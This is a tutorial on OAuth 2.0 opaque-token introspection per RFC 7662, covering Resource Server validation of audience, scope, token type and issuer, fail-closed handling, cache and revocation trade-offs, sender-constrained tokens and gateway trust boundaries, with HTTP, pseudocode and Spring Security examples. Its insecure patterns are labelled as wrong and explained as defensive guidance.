# Introspection Endpoint for Opaque Tokens

## Learning Objectives

After this lesson, you will be able to:

- Explain **opaque access tokens** and why a Resource Server (RS) typically must ask the **Authorization Server (AS)** about token state instead of reading claims directly like a JWT.
- Describe the role of the **introspection endpoint** per RFC 7662 in authentication, authorization, and token lifecycle management.
- Analyze the **HTTP POST** request, the **token** parameter, the optional **token_type_hint**, TLS requirements, and caller authentication/authorization for introspection.
- Interpret the **active=true/false** response and optional metadata: **scope, client_id, sub, aud, iss, exp, nbf, iat, jti, token_type**.
- Distinguish an inactive token from an invalid introspection caller and an unavailable AS; handle **fail closed** properly.
- Design an RS that checks **audience, scope, token type, issuer, expiration, and resource/tenant permissions**, rather than relying solely on `active=true`.
- Understand the trade-offs between **introspection caching, revocation freshness, latency, and availability**, along with DPoP/mTLS sender-constraining.
- Use HTTP examples, Mermaid diagrams, Java/Spring Security, pseudocode, and negative tests to evaluate implementations.

## 1. What Problem Does Introspection Solve?

In OAuth 2.0, an **access token** is a credential that a client presents to a Resource Server to request access to data or actions. There are two common styles:

- **JWT access token:** contains claims according to a token profile; the RS can verify the signature, issuer, audience, and lifetime using a trusted key configuration.
- **Opaque access token:** a value that the RS **must not assume it can decode or extract claims from on its own**. The AS may store the token as a reference to a grant record and manage its state centrally.

Example of a **synthetic** opaque token:

~~~text
EXAMPLE_OPAQUE_ACCESS_TOKEN_8nR31vkT
~~~

Looking at that token string, the RS cannot reliably tell:

- Which AS issued the token?
- Has the token been revoked or expired?
- Is the token intended for the Orders API or the Payments API?
- Does the token have the **orders:read** scope?
- Which principal/client does the token belong to?
- Is the token bound to a sender key/certificate?

**OAuth 2.0 Token Introspection** per **RFC 7662** provides a protocol for an authorized RS to send a token to the AS and receive its status along with the necessary metadata.

~~~text
Client -> Orders API: Bearer opaque access token
Orders API -> AS: HTTPS POST /introspect with token, RS authentication
AS -> Orders API: JSON {active, permitted metadata}
Orders API: check audience, scope, type, principal, permission
Orders API -> Client: data or denial
~~~

**Introspection does not issue new access tokens.** Nor does it replace the RS checking permissions on each individual resource.

## 2. Roles and Trust Boundaries

| Party | Responsibility | Must Not Assume |
| --- | --- | --- |
| **OAuth Client** | Request an access token with the right grant/resource/scope and send the token to the API. | Holding a Bearer token allows calling every API. |
| **Authorization Server** | Issue tokens, manage state, authenticate the introspecting caller, decide what metadata to return. | Anyone sending a token is authorized to view that token's claims. |
| **Resource Server** | Extract the token from the request, introspect at a trusted AS, enforce audience/scope/permission policies. | `active=true` means every request is valid. |
| **End-User/Resource Owner** | May be the subject of a grant. | Every token is tied to an End-User; `client_credentials` can be a service principal. |

~~~mermaid
sequenceDiagram
    participant C as OAuth Client
    participant RS as Orders Resource Server
    participant AS as Authorization Server
    participant DB as Token/Grant Store

    C->>RS: GET /api/orders, Bearer opaque AT
    RS->>AS: HTTPS POST /introspect with token and RS authentication
    AS->>AS: Authenticate and authorize RS for introspection
    AS->>DB: Look up token, grant, expiry, revocation
    DB-->>AS: Metadata and status
    AS-->>RS: active + permitted metadata
    RS->>RS: Check type, issuer, aud, scope, resource permissions
    alt All checks pass
        RS-->>C: Permitted data
    else Token or permissions invalid
        RS-->>C: 401/403 per scenario
    end
~~~

**Two distinct decisions:**

1. The AS determines whether the token is active and whether the caller is allowed to receive its metadata.
2. The RS determines whether the token is **intended for the right API** and whether the principal/client is authorized to perform the action on the specific resource.

An introspection result does not shift all business authorization responsibility onto the AS.

## 3. How Do Opaque Tokens Differ from JWTs?

| Criterion | Opaque Access Token | JWT Access Token |
| --- | --- | --- |
| **Format** | Opaque/reference string defined by the AS. | JWT with header/payload and signature per profile. |
| **Does RS read claims directly?** | No; requires a verification mechanism from a trusted AS/store. | Yes, after verifying signature/issuer/algorithm. |
| **Revocation state** | The AS can return `active=false` upon introspection. | Offline JWT requires an additional denylist/introspection/TTL/policy if fast revocation is needed. |
| **Per-check cost** | May require a network round-trip or cache. | Local verification is usually faster. |
| **Copying risk** | Yes, if it is a Bearer token. | Yes, if it is a Bearer token. |
| **Audience/scope** | Metadata returned by the AS under contract. | Claims inside the signed token per profile. |
| **Sender-constraining** | Can be supported per profile. | Can be supported per profile. |

**Opaque does not automatically mean safer than JWT in every case.** It prevents the RS from having to parse token structure itself and can support centralized state. However, if the RS **skips checking audience/scope**, an active opaque token can still be misused on the wrong API.

Do not write:

~~~text
if token contains ".":
    trust decoded JWT
else:
    trust opaque token
~~~

The string shape does not prove the issuer or token type. The RS must be configured with the token profile and trust domain.

### Access, ID, and Refresh Tokens Have Distinct Purposes

- **Access token** is intended for the Resource Server.
- **ID token** in OIDC is an authentication assertion intended for the Relying Party/client.
- **Refresh token** is intended for the Authorization Server token endpoint to obtain new tokens.

Even if the AS recognizes a refresh token during introspection, **the RS must never treat it as a valid access token**.

## 4. What Interface Does RFC 7662 Specify?

**RFC 7662 — OAuth 2.0 Token Introspection** specifies:

- The endpoint accepts **HTTP POST** requests.
- The body is **application/x-www-form-urlencoded**.
- The **token** parameter is required.
- **token_type_hint** is optional and only advisory.
- The endpoint **must be protected by TLS**.
- The AS must **authenticate/authorize the caller** to prevent arbitrary token queries.
- The JSON response has a required boolean **active** field.
- Other metadata **is not always returned**.

Example synthetic endpoints:

~~~text
Authorization endpoint:
    https://identity.example.test/oauth2/authorize

Token endpoint:
    https://identity.example.test/oauth2/token

Introspection endpoint:
    https://identity.example.test/oauth2/introspect
~~~

The path names are only examples. If the AS supports metadata per **RFC 8414**, trusted configuration may contain **introspection_endpoint**. The RS must obtain this URI only from **trusted issuer metadata/configuration**.

**Do not obtain the introspection URL from a query parameter, JWT header, or the opaque token itself sent by the caller.** Doing so can cause SSRF and credential leakage.

## 5. HTTP Introspection Request

The client sends a Bearer token to the Orders API:

~~~http
GET /api/orders?status=OPEN HTTP/1.1
Host: orders.example.test
Authorization: Bearer EXAMPLE_OPAQUE_ACCESS_TOKEN
~~~

The Orders API sends the token to the AS:

~~~http
POST /oauth2/introspect HTTP/1.1
Host: identity.example.test
Authorization: Basic EXAMPLE_ORDERS_RS_AUTH
Content-Type: application/x-www-form-urlencoded
Accept: application/json

token=EXAMPLE_OPAQUE_ACCESS_TOKEN&token_type_hint=access_token
~~~

The `EXAMPLE` values are illustrative only. In practice, the connection must be **HTTPS** and credentials must be protected. HTTP Basic uses Base64, which **does not encrypt secrets**, so it does not replace TLS.

### Request Fields

| Field | Required? | Meaning |
| --- | --- | --- |
| **token** | Yes. | The token the RS wants the AS to inspect. |
| **token_type_hint** | No. | Hint about the token type, e.g. `access_token`, to help the AS optimize lookup. |
| **RS authentication** | Per AS policy; endpoint must be protected. | Identifies and authorizes the party querying the token. |
| **Profile-specific fields** | Depends on AS. | Metadata bindings per an extension contract. |

### `token_type_hint` Does Not Validate Token Type

A caller may send `token_type_hint=access_token` even when the actual token is not an AT. **The AS must not treat the hint as proof**; nor may the RS use the hint in place of checking the token type in the response/profile.

### Do Not Send the Token in the URL

Wrong:

~~~http
GET /oauth2/introspect?token=EXAMPLE_OPAQUE_ACCESS_TOKEN HTTP/1.1
Host: identity.example.test
~~~

URLs can be recorded in proxy/access logs, analytics, or browser history. RFC 7662 uses a **POST form body**, and systems must still redact the **body containing the token** from logs.

## 6. Response When a Token Is Active

The AS authenticates the caller, verifies the token, and returns an illustrative response:

~~~http
HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: no-store
Pragma: no-cache

{
  "active": true,
  "client_id": "dashboard-web",
  "token_type": "Bearer",
  "scope": "orders:read",
  "sub": "pairwise-user-72a9",
  "aud": "https://orders.example.test/api",
  "iss": "https://identity.example.test",
  "iat": 1730000000,
  "nbf": 1730000000,
  "exp": 1730000900,
  "jti": "example-token-id"
}
~~~

These `NumericDate` values belong to synthetic past data and are **not current credentials**.

**`active` is the required RFC 7662 field; many other fields are optional.** Never assume every AS returns `aud`, `iss`, `token_type`, `exp`, or `sub`. The RS needs a concrete metadata contract to determine whether it has enough data to verify the token.

### What Does `active=true` Say?

It indicates that the AS considers the token **active at the time of processing**, within the scope of information the AS is permitted to disclose to the caller.

**It does not by itself state that:**

- The token was issued for the current API.
- The token has the endpoint's required scope.
- The principal has permissions in the tenant or on the record.
- The token is definitely an access token rather than another token type.
- The caller holds proof for a sender-bound token.
- The token cannot be revoked after the response or cached result.
- The action complies with business policy.

## 7. Meaning of Metadata in the Response

| Field | Meaning | Required Check |
| --- | --- | --- |
| **active** | Token is active according to the AS. | Proceed only if boolean `true`. |
| **client_id** | OAuth client that received the token. | Can enforce a client allowlist. |
| **scope** | Granted scopes, usually a space-separated string. | Check exact endpoint scope, not substring. |
| **token_type** | Token type per the AS, e.g., `Bearer`. | Accept only supported token profiles. |
| **sub** | Subject per issuer/grant. | Distinguish End-User from service principal. |
| **aud** | Intended Resource Server/recipient. | Check exact identifier of the current RS. |
| **iss** | Issuer that minted the token. | Check trusted issuer. |
| **exp** | Token expiry as `NumericDate`. | Check expiration and cap cache TTL. |
| **nbf** | Token is not valid before this time. | Check per profile. |
| **iat** | Time when the token was issued. | Apply freshness policy if needed. |
| **jti** | Token identifier. | Audit/revocation if used by profile; does not replace authz. |
| **username** | Friendly name if provided by the AS. | Do not use as a trusted identity key. |

### Audience Is Not Client ID

Example:

~~~text
client_id = dashboard-web
aud = https://orders.example.test/api
~~~

`client_id` identifies the **application that was issued the token**, whereas `aud` is the **API authorized to receive the token**. An RS checking `aud` properly does not compare `client_id` against the API name.

### Scope Must Be Matched as Exact Values

Example granted scopes:

~~~text
orders:read orders:search
~~~

Right:

~~~text
required = "orders:read"
granted = splitBySpaces(scope)
allow only if required is an exact member of granted
~~~

Wrong:

~~~text
scope.includes("read")
scope.startsWith("orders")
~~~

Similar or overlapping scope names do not imply the same permission.

## 8. Response When a Token Is Inactive

A token may:

- Not exist at the AS.
- Be expired or not yet within its validity window.
- Have been revoked.
- Have a disabled grant/client under policy.
- Not belong to a type supported by the AS.
- Not be permitted for disclosure to the introspecting caller.

An information-protecting response:

~~~http
HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: no-store

{
  "active": false
}
~~~

**HTTP 200 only means the introspection request was processed**; it does not prove the access token is valid.

RFC 7662 recommends **not returning additional information about an inactive token beyond `active=false`**. This helps limit **token enumeration** and claims disclosure.

### Actions for the RS

1. Do not create an authenticated principal from the token.
2. Do not execute the API action.
3. Return an appropriate error, typically HTTP **401** with Bearer error **invalid_token** per RFC 6750.
4. Do not log the raw token.
5. Do not send the token sequentially to other AS instances to hunt for one that returns `active=true`.

**`active=false` is not an invitation to skip verification** or grant default access when the endpoint is busy.

## 9. Distinguishing Inactive Tokens, Invalid Callers, and Unavailable AS

| Introspection Response | Meaning | What RS Should Do |
| --- | --- | --- |
| **HTTP 200, active=true**, valid schema and metadata | Token may proceed through authorization checks. | Check type/iss/aud/scope/permission. |
| **HTTP 200, active=false** | Token is not confirmed active by the AS. | Reject the token. |
| **HTTP 401/403** | RS caller's credential/authorization is invalid. | Deny access, alert on configuration. |
| **HTTP 5xx, timeout, TLS error** | No trustworthy verification result. | Fail closed, handle operational error. |
| **HTTP 200 malformed JSON** | No valid metadata available. | Fail closed and log an alert. |
| **active=true but wrong aud** | Token is active but intended for a different RS. | Reject. |
| **active=true but missing scope** | Token is active but lacks endpoint permission. | Reject authorization. |

### A. Inactive Token

~~~http
HTTP/1.1 200 OK
Content-Type: application/json

{"active":false}
~~~

The RS returns `401 invalid_token` per the Bearer profile.

### B. RS Not Authorized to Introspect

~~~http
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Basic realm="introspection"
~~~

This is an **RS caller authentication error with the AS**, not proof that the token is inactive. Do not turn an AS HTTP 401 into `active=true` or assume every user token was revoked; investigate credentials and configuration.

### C. AS Timeout/503

If the AS does not return a result, the RS cannot verify the token. **Do not allow the request by default branch.** HTTP 503 may be returned to the client per operational policy to distinguish an unavailable AS from an invalid token, while **still blocking access**.

### 401 vs. 403 When Returning an API Response

- **401 Unauthorized**: Bearer token missing, invalid, or unacceptable.
- **403 Forbidden**: token/principal is verified, but lacks scope or permission.

For Bearer tokens, RFC 6750 defines errors such as `invalid_token` and `insufficient_scope`. The exact HTTP status depends on the gateway/framework/policy; **do not leak secrets or sensitive claims in error messages**.

## 10. Core Rule: `active=true` Is Not Enough

Wrong:

~~~text
if introspectionResponse.active == true:
    allowAllRequests()
~~~

Better:

~~~text
ALLOW =
    response comes from configured trusted AS over authenticated TLS
    AND response.active is boolean true
    AND token type/profile is supported access token
    AND issuer is expected
    AND audience includes exact RS identifier
    AND token time constraints satisfy policy
    AND required scope is granted
    AND sender proof is valid when binding is required
    AND client/principal has permission
    AND resource/tenant policy allows action
~~~

Do not substitute issuer or scope for **audience**. Do not use a browser-submitted role to replace server-side permissions.

### When `aud` or Required Metadata Is Missing

If the RS is configured to **require audience restriction**, yet the AS returns `active=true` **without `aud`**, the RS lacks sufficient information to accept under the contract. It must **reject or rely on a designed, trusted recipient-binding mechanism**, never assuming the token is valid for all APIs.

### Multiple Issuers

If the RS supports multiple AS instances, do not automatically POST the same opaque token to **every introspection endpoint**. Doing so leaks the credential to issuers that did not mint the token. Use trusted issuer routing/context, or separate trust domains/RS instances when the issuer cannot be determined safely.

## 11. Decision Flow at the Resource Server

~~~mermaid
flowchart TD
    A["Request with opaque Bearer token"] --> B{"Valid token/transport?"}
    B -->|No| U["401 authentication failure"]
    B -->|Yes| C["POST /introspect to trusted AS"]
    C --> D{"Valid introspection HTTP/auth/JSON?"}
    D -->|No| S["Fail closed; report operational error"]
    D -->|Yes| E{"active == true?"}
    E -->|No| U
    E -->|Yes| F{"Token type, iss, aud, time valid?"}
    F -->|No| U
    F -->|Yes| G{"Valid sender proof if required?"}
    G -->|No| U
    G -->|Yes| H{"Endpoint scope sufficient?"}
    H -->|No| V["403 insufficient_scope"]
    H -->|Yes| I{"Principal/tenant/resource permission sufficient?"}
    I -->|No| W["403/404 per policy"]
    I -->|Yes| OK["Execute business logic"]
~~~

**A request must never modify data, send emails, or invoke privileged downstream services before validation completes.**

If multiple Authorization Servers exist, route tokens via **trusted context**; do not probe every AS to find one returning `active=true`, as that constitutes credential exfiltration.

## 12. How Does the Authorization Server Protect Introspection?

Introspection is not merely a database query returning JSON to any request. The AS is responsible for:

1. **Authenticating the caller** using `client_secret_basic`, `private_key_jwt`, mTLS, or a valid registered and supported mechanism.
2. **Authorizing which tokens the caller** may introspect; Orders RS should not necessarily read metadata of Payments tokens.
3. **Looking up the token/grant** and evaluating existence, expiry, revocation, client/grant status, and time constraints.
4. **Returning only necessary metadata** per RS permissions; avoid leaking PII, inactive tokens, or overly broad claims.
5. **Protecting queries** with TLS, rate limiting, auditing, and token-store management.
6. **Returning the right schema**, never returning `active` as a string or defaulting to `true` on database errors.

Example policy:

~~~text
orders-rs:
    may introspect tokens intended for Orders

payments-rs:
    may introspect tokens intended for Payments

unregistered-caller:
    not permitted to use the introspection endpoint
~~~

### `active=false` Protects Information

If a token does not exist or is not permitted to be disclosed to the caller, the AS can return JSON containing only `active=false`. Do not provide `username`, `client_id`, scopes, or detailed reasons for inactive tokens; doing so can create a **token enumeration oracle**.

### Token Store

The AS can store a **lookup identifier/hash of high-entropy opaque tokens** instead of multiple plaintext copies. It must manage indexes, token uniqueness, lifecycle, cleanup, and token revocation. Never log raw tokens in database queries or debug logs.

## 13. Pseudocode for an AS-Side Introspection Endpoint

~~~text
function introspect(request):
    require HTTPS
    require POST with valid form body
    require exactly one nonempty token field

    caller = authenticateIntrospectionCaller(request)
    if caller invalid:
        return HTTP_401_WITHOUT_TOKEN_DETAILS

    if caller not authorized to introspect:
        return HTTP_403_WITHOUT_TOKEN_DETAILS

    token = request.form["token"]
    if token exceeds sizeLimit:
        return safeRequestError()

    hint = optionalTokenTypeHint(request)
    record = secureLookupToken(token, hint)

    if record missing:
        return HTTP_200_JSON({ "active": false })

    if not callerMayInspect(caller, record):
        return HTTP_200_JSON({ "active": false })

    if tokenExpiredOrRevokedOrGrantInvalid(record):
        return HTTP_200_JSON({ "active": false })

    metadata = allowedMetadataForCaller(caller, record)

    return HTTP_200_JSON({
        "active": true,
        "client_id": metadata.clientId,
        "token_type": metadata.type,
        "scope": metadata.grantedScopes,
        "aud": metadata.audience,
        "iss": metadata.issuer,
        "sub": metadata.subject,
        "iat": metadata.issuedAt,
        "nbf": metadata.notBefore,
        "exp": metadata.expiresAt
    })
~~~

**Pseudocode is not a production AS.** Aside from `active`, fields may be omitted if data is unavailable or the caller is not allowed to see them. The AS must protect client authentication, replay/rate limits, DB errors, privacy policies, and token lifecycle according to its architecture.

An insufficiently privileged caller must not receive specific internal reasons why a token is invalid.

## 14. Authorization Pseudocode at the Orders API

~~~text
function getOrder(request):
    bearer = strictParseOneBearerCredential(request)
    if bearer missing or malformed:
        DENY_401()

    response = trustedAsClient.introspect(
        endpoint = configuredIntrospectionUri,
        rsAuthentication = dedicatedOrdersCredential,
        token = bearer,
        tokenTypeHint = "access_token"
    )

    if response HTTP/auth/schema invalid:
        FAIL_CLOSED_WITH_OPERATIONAL_ERROR()

    if response.active is not boolean true:
        DENY_401()

    requireTrustedIssuer(response.iss)
    requireSupportedAccessTokenType(response.token_type)
    requireAudience(response.aud, "https://orders.example.test/api")
    requireValidTimes(response.exp, response.nbf)

    if senderProofRequired:
        requireProofMatchesTokenAndCurrentRequest(request, response)

    scopes = exactScopeSet(response.scope)
    if "orders:read" not in scopes:
        DENY_403("insufficient_scope")

    principal = trustedPrincipal(
        issuer = response.iss,
        subject = response.sub,
        clientId = response.client_id
    )

    order = database.loadOrder(request.orderId)
    if not policy.canRead(principal, order.tenant, order):
        DENY_403()

    return safeOrderRepresentation(order)
~~~

Key conditions:

- **audience** is matched exactly against a trusted resource identifier.
- **scope** is parsed into a set of values, not substring-checked.
- **sub** can be a user or service principal, depending on the grant/profile.
- **tenant** must be verified against actual data, not solely from a caller-supplied `X-Tenant-Id`.
- **`token_type_hint` is not proof** and does not replace the token type/profile field.
- Never take the AS endpoint or expected audience from an Internet request.

## 15. Java/Spring Security: Configuring Opaque Token Introspection

Spring Security Resource Server provides the **OpaqueTokenIntrospector** interface to call the AS and obtain a principal from the introspection result.

~~~java
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.Customizer;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.oauth2.server.resource.introspection.NimbusOpaqueTokenIntrospector;
import org.springframework.security.oauth2.server.resource.introspection.OpaqueTokenIntrospector;
import org.springframework.security.web.SecurityFilterChain;

@Configuration
public class OrdersOpaqueTokenSecurity {

    private static final String INTROSPECTION_URI =
            "https://identity.example.test/oauth2/introspect";

    @Bean
    OpaqueTokenIntrospector tokenIntrospector() {
        // Demo: load credentials from a secret manager/secure config.
        String rsClientId = System.getenv("ORDERS_RS_CLIENT_ID");
        String rsSecret = System.getenv("ORDERS_RS_INTROSPECTION_SECRET");

        return new NimbusOpaqueTokenIntrospector(
                INTROSPECTION_URI,
                rsClientId,
                rsSecret
        );
    }

    @Bean
    SecurityFilterChain apiChain(HttpSecurity http) throws Exception {
        http
            .securityMatcher("/api/**")
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/orders/**")
                    .hasAuthority("SCOPE_orders:read")
                .anyRequest().authenticated()
            )
            .oauth2ResourceServer(oauth ->
                oauth.opaqueToken(Customizer.withDefaults())
            );

        return http.build();
    }
}
~~~

### Limitations of This Example

- This is an **architectural** example, not a complete production Resource Server.
- Some constructors/classes may change or be deprecated depending on the Spring Security version; use the project's actual API when implementing.
- **audience, issuer, token type, and exp/nbf** still require validators or a trusted metadata contract. Do not assume enabling introspection alone checks all API conditions.
- Scopes must map properly to **GrantedAuthority**, and authorization rules must check specific methods, routes, and tenants.
- Client secrets must reside in a secret manager, be rotated, and never be committed or logged.
- Add HTTP timeouts, TLS/certificate validation, connection pooling, rate limits, and a cache policy.
- If using DPoP/mTLS-bound ATs, proof validation is required at the RS/gateway.
- Distinguish AS 401/503 errors from **`active=false`**, failing closed properly.

## 16. Java: Checking Audience on Introspection Metadata

Below is a **wrapper around an already-trusted introspector** that makes no HTTP calls itself. It blocks opaque tokens not intended for Orders.

~~~java
import java.util.Collection;
import java.util.Objects;

import org.springframework.security.oauth2.core.OAuth2AuthenticatedPrincipal;
import org.springframework.security.oauth2.server.resource.introspection.OAuth2IntrospectionException;
import org.springframework.security.oauth2.server.resource.introspection.OpaqueTokenIntrospector;

public final class OrdersAudienceIntrospector
        implements OpaqueTokenIntrospector {

    private static final String EXPECTED =
            "https://orders.example.test/api";

    private final OpaqueTokenIntrospector delegate;

    public OrdersAudienceIntrospector(OpaqueTokenIntrospector delegate) {
        this.delegate = Objects.requireNonNull(delegate);
    }

    @Override
    public OAuth2AuthenticatedPrincipal introspect(String token) {
        OAuth2AuthenticatedPrincipal principal = delegate.introspect(token);

        Object audience = principal.getAttribute("aud");
        boolean matches = EXPECTED.equals(audience);

        if (!matches && audience instanceof Collection<?> items) {
            matches = items.contains(EXPECTED);
        }

        if (!matches) {
            throw new OAuth2IntrospectionException(
                "Access token audience mismatch"
            );
        }

        return principal;
    }
}
~~~

One way to wire it (illustrative code):

~~~java
OpaqueTokenIntrospector delegate =
        new NimbusOpaqueTokenIntrospector(
            trustedIntrospectionUri,
            rsClientId,
            rsSecret
        );

OpaqueTokenIntrospector forOrders =
        new OrdersAudienceIntrospector(delegate);
~~~

**The wrapper only checks `aud`**; it does not check issuer, token type, scope, or business permissions. The example allows `aud` as a string or a collection containing Orders; if the contract requires a **single-audience**, reject collections with multiple audiences. Missing `aud` fields must also be rejected per policy.

Do not apply the wrapper to JSON metadata self-reported by an HTTP client. **The delegate must verify that the introspection result genuinely came from a trusted AS.**

## 17. Service Token Introspection and Multi-Tenant Authorization

A response may look like:

~~~json
{
  "active": true,
  "client_id": "nightly-report-worker",
  "sub": "nightly-report-worker",
  "aud": "https://orders.example.test/api",
  "scope": "orders:read",
  "token_type": "Bearer"
}
~~~

This may be an access token from the **`client_credentials` grant**, not a logged-in user's ID.

If an endpoint requires an End-User to approve an order, `active=true` and a matching `aud` are still **insufficient**. The RS must check principal type, the `orders:approve` scope, tenant permissions, and business rules such as separation of duties.

For example, a worker permitted to read only `tenant-blue` requests `tenant-green` data:

~~~http
GET /api/tenants/tenant-green/orders HTTP/1.1
Host: orders.example.test
Authorization: Bearer EXAMPLE_OPAQUE_ACCESS_TOKEN
~~~

The RS must determine the true tenant of the resource and evaluate the principal's permissions. Do not fully trust the path or a client-supplied `X-Tenant-Id`.

A subject identifier must be interpreted according to the **issuer and principal type**; do not conflate a service with `sub=admin` with an End-User admin.

## 18. Token Type and Principal Mapping Must Not Be Inferred

Different tokens may be stored together in the AS token store. A refresh token may still be recognized by the AS, yet **a Resource Server must never accept an RT as an access token**.

If introspection metadata does not provide enough data to distinguish token types per the contract, the RS needs additional verification mechanisms or must reject. `token_type_hint` from the request **does not replace token-type evidence**.

Similarly:

- An **OIDC ID token** is for the client/Relying Party, not a Bearer AT for the Orders API.
- An **access token** is for the API matching `aud`.
- A **refresh token** is used only at the AS token endpoint per grant.
- A **service access token** does not implicitly carry an End-User identity.

Even a validly signed JWT does not automatically become an access token for every API if its type or audience is wrong. Purpose-separation rules must be applied consistently to opaque tokens via introspection.

## 19. Introspection Caching: Performance vs. State Freshness

With opaque tokens, an RS may require a network round-trip to the AS on every request. Under high load, this increases latency, AS availability dependency, and pressure on the token store.

**Introspection caching** can reduce costs but introduces a **window of accepting stale state**.

### Example of Revocation During Cache Lifetime

~~~text
10:00:00  RS introspects T, AS returns active=true, exp in 10 minutes.
10:00:10  RS caches result with 90-second TTL.
10:00:30  AS revokes T.
10:01:00  RS may still use cached active=true.
10:01:40  Cache expires; next introspection returns active=false.
~~~

If a request has high financial impact, a 90-second delay in reflecting revocation may be **unacceptable**. For a low-sensitivity data API, an organization might choose a different TTL based on risk/SLA.

### Bounding Cache TTL

A conceptual formula:

~~~text
cacheExpiry = min(
    now + configuredMaxCacheTtl,
    tokenExp - safetyMargin
)
~~~

This formula can only be used when `exp` is present and properly understood. In addition, you must:

- Bound maximum latency for token revocation and client/grant disabling.
- Never cache responses missing `exp` indefinitely when the contract requires `exp`.
- Partition the cache by **issuer, token identity, and Resource Server caller context**.
- Never use a result returned by the AS specifically for Payments RS for Orders RS.
- Secure cached metadata: it may contain `sub`/PII and scopes.
- Have explicit eviction, max-size, rate limits, concurrency controls, and metrics.

### Wrong Cache Keys Can Leak Access

Wrong:

~~~text
cacheKey = clientId
cacheKey = token.substring(0, 4)
cacheKey = token_type_hint
~~~

It is better to base the key on the exact token or a **collision-resistant** fingerprint, issuer, RS disclosure context, and policy version when it affects the result.

Using an HMAC fingerprint with an internal key for telemetry can avoid writing raw tokens to logs; do not store plaintext tokens in labels or error messages.

### Negative Caching and AS Errors

Briefly caching `active=false` can help mitigate token enumeration/rate abuse, but do not confuse:

- **`active=false`** is a valid response from the AS.
- **timeout/HTTP 503/HTTP 401 caller failure** is a verification or operational error, not proof of an inactive token.

Never cache HTTP 503 as `active=true` or automatically enable authentication bypass when the AS is overloaded.

### Single-Flight and Circuit Breaker

If the same token is used across 100 concurrent requests while the cache is cold, the RS can coalesce introspection calls for the same **token/context**. However, do not substitute a different token and do not extend cache lifetimes beyond policy. A circuit breaker must protect availability while still **failing closed on authorization**.

## 20. Revocation, TTL, and Dynamic State

**RFC 7009 OAuth Token Revocation** provides a protocol for revoking tokens in supported contexts. An AS can also render a token inactive when:

- The client is disabled or its credentials are locked.
- The grant is revoked.
- An RT family is revoked per security policy.
- The token expires, is marked compromised, or no longer meets state policy.

~~~mermaid
sequenceDiagram
    participant C as Client
    participant RS as Orders API
    participant AS as Authorization Server

    C->>RS: Bearer token T
    RS->>AS: Introspect T
    AS-->>RS: active=true
    RS->>RS: Cache result per TTL
    C->>AS: Revoke T per permission/policy
    AS-->>C: Revocation response
    C->>RS: Attempt to reuse T
    Note over RS: Old cache may still hold active=true
    RS->>AS: Introspect after TTL or invalidation
    AS-->>RS: active=false
    RS-->>C: 401 invalid_token
~~~

**Introspection makes token state centrally checkable, but it does not guarantee immediate revocation at the RS if caching or replication lag exists.**

### Offline JWT vs. Online Opaque

An RS verifying JWTs completely offline typically relies on `exp` and separate mechanisms for state updates. With opaque tokens, an RS querying the AS can learn about revocations closer to real time, **though latency depends on each check and caching**.

Do not claim opaque tokens are always revoked instantaneously or that JWTs cannot be revoked; both depend on the architecture.

### Rights Changed After Token Issuance

Even when the AS returns `active=true`, permission to read an Order may have been revoked in Orders' permission store. The RS may need a **per-request policy lookup** for sensitive data; scope/role metadata is a grant-time snapshot and does not replace resource authorization.

## 21. Sender-Constrained Opaque Tokens: Proof Still Required

An access token can be bound to a **DPoP key** or an **mTLS client certificate** per profile.

Example extended metadata containing confirmation:

~~~json
{
  "active": true,
  "aud": "https://payments.example.test/api",
  "scope": "payments:reconcile",
  "cnf": {
    "jkt": "EXAMPLE_DPOP_KEY_THUMBPRINT"
  }
}
~~~

Values are illustrative; the exact representation must follow the AS/RS/profile.

**`cnf` itself does not prove the current caller holds the key.** The RS must verify the proof accompanying **this request**:

- With **DPoP (RFC 9449)**: verify proof signature, method, URI, timestamps, `jti`/replay, nonce when required, and the key thumbprint bound to the token.
- With **mTLS certificate-bound ATs (RFC 8705)**: verify the TLS channel's client certificate and binding thumbprint/token per profile.
- With **Bearer tokens** lacking sender binding: a copy can be used at the valid audience while the token remains valid.

**Introspection returning `active=true` does not replace proof-of-possession.** Nor does audience restriction replace sender proof; each protects a different aspect.

### Compromised Browser/Client Runtime

Even when a key cannot be exported, malicious code running inside the client runtime can ask the application to sign/send requests. Sender-constraining reduces external token replay; it does not replace XSS defense, least privilege, and auditing.

## 22. Introspection at API Gateways and Service Meshes

~~~mermaid
flowchart LR
    C["OAuth Client"] -->|"Opaque Bearer token"| G["API Gateway"]
    G -->|"POST /introspect"| AS["Authorization Server"]
    G -->|"Trusted verified context"| O["Orders Service"]
    G -->|"Other route"| P["Payments Service"]
    O --> D[("Orders DB")]
~~~

There are two models:

**A. Each Resource Server introspects independently.** Each API checks its own audience/scope/permissions. The advantage is independent trust boundaries; the downside is distributing configuration and extra network calls.

**B. Gateway introspects and forwards trusted context.** Safe only when:

1. The gateway cannot be bypassed by the Internet or untrusted clients.
2. External headers are stripped or overwritten before internal forwarding.
3. The Gateway→Backend hop is authenticated/protected via mTLS or an equivalent method.
4. The gateway checks that **the token audience matches the logical resource/backend**.
5. The backend still enforces tenant and resource permissions.

A client could send:

~~~http
X-Token-Active: true
X-Token-Scope: orders:approve
X-Token-Audience: orders-api
X-Authenticated-Subject: admin
~~~

**Never trust those headers unless they originate from a trusted authentication component.** Even if mTLS protects the internal hop, it does not fix a wrong-audience token at ingress.

### A Gateway Can Be a Logical Resource Server

If multiple backends are organized as one logical RS, the audience may belong to a unified gateway/resource identifier by contract. If each backend has its own audience, the gateway must distinguish routes/recipients. **Never infer the expected audience from a browser-sent `Host` header or arbitrary service-name string concatenation.**

## 23. Multi-Issuer, Metadata Discovery, and SSRF

An Orders API may have to support multiple issuers, yet an opaque token does not necessarily advertise its issuer in a form the RS trusts.

A wrong approach:

~~~text
for every configuredAuthorizationServer:
    POST incomingToken to its introspectionEndpoint
    if active=true:
        accept token
~~~

This **leaks credentials** to AS instances that did not issue the token and can violate trust boundaries.

Safer options:

- Determine the expected issuer from **client registration/trust context** or a designed/controlled token routing mechanism.
- Do not use arbitrary token prefixes or client-sent headers as trusted sources if an attacker can control them.
- Obtain the introspection endpoint from **trusted, configured issuer metadata**, not from the token.
- Separate APIs/trust domains if the issuer cannot be determined safely.
- Use dedicated introspection credentials per issuer/RS.
- Constrain token acceptance conditions by issuer, audience, token profile, and client allowlist.

